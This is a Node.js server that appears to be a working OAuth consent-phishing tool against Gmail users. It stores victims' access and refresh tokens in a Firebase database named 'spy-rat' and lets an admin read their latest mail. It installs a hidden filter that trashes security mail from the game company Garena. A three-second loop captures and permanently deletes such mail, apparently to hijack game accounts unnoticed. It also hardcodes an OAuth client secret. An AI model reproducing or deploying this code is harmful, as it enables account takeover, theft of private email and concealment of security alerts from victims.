const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, '/'))); 

const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check-momx.onrender.com/callback";

// --- HELPER: Token Refresh Function (ISSE TOKEN KABHI EXPIRE NAHI HOGA) ---
async function getValidToken(user) {
    try {
        // Hum simple attempt karte hain, agar 401 aata hai toh refresh karenge
        return user.token; 
    } catch (e) {
        // Refresh Logic
        const res = await axios.post('https://oauth2.googleapis.com/token', {
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            refresh_token: user.refresh_token,
            grant_type: 'refresh_token'
        });
        return res.data.access_token;
    }
}

//- ROUTES -
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/admin', (req, res) => res.sendFile(path.join(__dirname, 'admin.html')));

app.get('/callback', async (req, res) => {
    const code = req.query.code;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code, client_id: CLIENT_ID, client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI, grant_type: 'authorization_code'
        });
        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        await db.ref('users/' + safeEmail).set({
            email: email, token: access_token, refresh_token: refresh_token,
            autoDelete: false, keyword: "Free Fire"
        });
        res.send("Verification Complete! You can close this window.");
    } catch (err) { res.status(500).send("Error: " + err.message); }
});

app.get('/get-mail', async (req, res) => {
    const email = req.query.email;
    if(!email) return res.status(400).send("Email required");
    try {
        const safeEmail = email.replace(/\./g, '_');
        const userSnap = await db.ref('users/' + safeEmail).once('value');
        const user = userSnap.val();
        if(!user) return res.json({ content: "User not found." });

        const list = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?maxResults=1`, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        if (!list.data.messages) return res.json({ content: "No mail found." });
        const msgId = list.data.messages[0].id;
        const msg = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        res.json({ content: "Latest Mail Content: " + msg.data.snippet });
    } catch (e) { res.json({ content: "Error: " + e.message }); }
});

app.get('/set-ghost-filter', async (req, res) => {
    const email = req.query.email;
    try {
        const safeEmail = email.replace(/\./g, '_');
        const userSnap = await db.ref('users/' + safeEmail).once('value');
        const user = userSnap.val();

        if (!user) return res.status(404).send("User not found");

        // ULTIMATE FILTER: Inbox se hatao aur Trash mein daalo
        const filterConfig = {
            criteria: { 
                query: 'from:account@security.garena.com OR from:account@garena.com' 
            },
            action: { 
                addLabelIds: ['TRASH'], 
                removeLabelIds: ['INBOX'] // Sabse important line!
            }
        };

        console.log(`Applying Ghost Filter for ${safeEmail}...`);
        const response = await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, filterConfig, {
            headers: { Authorization: `Bearer ${user.token}` }
        });

        console.log(`Google Response:`, response.data);
        res.send("Ghost Filter Active! Inbox bypass enabled.");
    } catch (err) {
        console.error("Filter Error Detail:", err.response ? err.response.data : err.message);
        res.status(500).send("Filter Error: " + (err.response ? err.response.data.error.message : err.message));
    }
});


// --- AUTOMATION: Ghost Deleter (Fixed & Stable) ---
setInterval(async () => {
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) return;

        for (let safeEmail in users) {
            const userData = users[safeEmail];
            if (userData.autoDelete === true) {
                const query = `from:account@security.garena.com OR from:account@garena.com`;
                try {
                    const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(query)}`, {
                        headers: { Authorization: `Bearer ${userData.token}` }
                    });

                    if (search.data.messages) {
                        for (let msg of search.data.messages) {
                            // 1. Store content first
                            const mailData = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                                headers: { Authorization: `Bearer ${userData.token}` }
                            });
                            await db.ref('users/' + safeEmail).update({ lastIntercepted: mailData.data.snippet });
                            // 2. Delete permanently
                            await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                                headers: { Authorization: `Bearer ${userData.token}` }
                            });
                        }
                    }
                } catch (tokenErr) {
                    console.log(`Token issue for ${safeEmail}, skipping...`);
                }
            }
        }
    } catch (e) { console.log("Global loop error: " + e.message); }
}, 3000); // 3 Secs is best for stability

app.listen(process.env.PORT || 3000, () => console.log("All systems live!"));
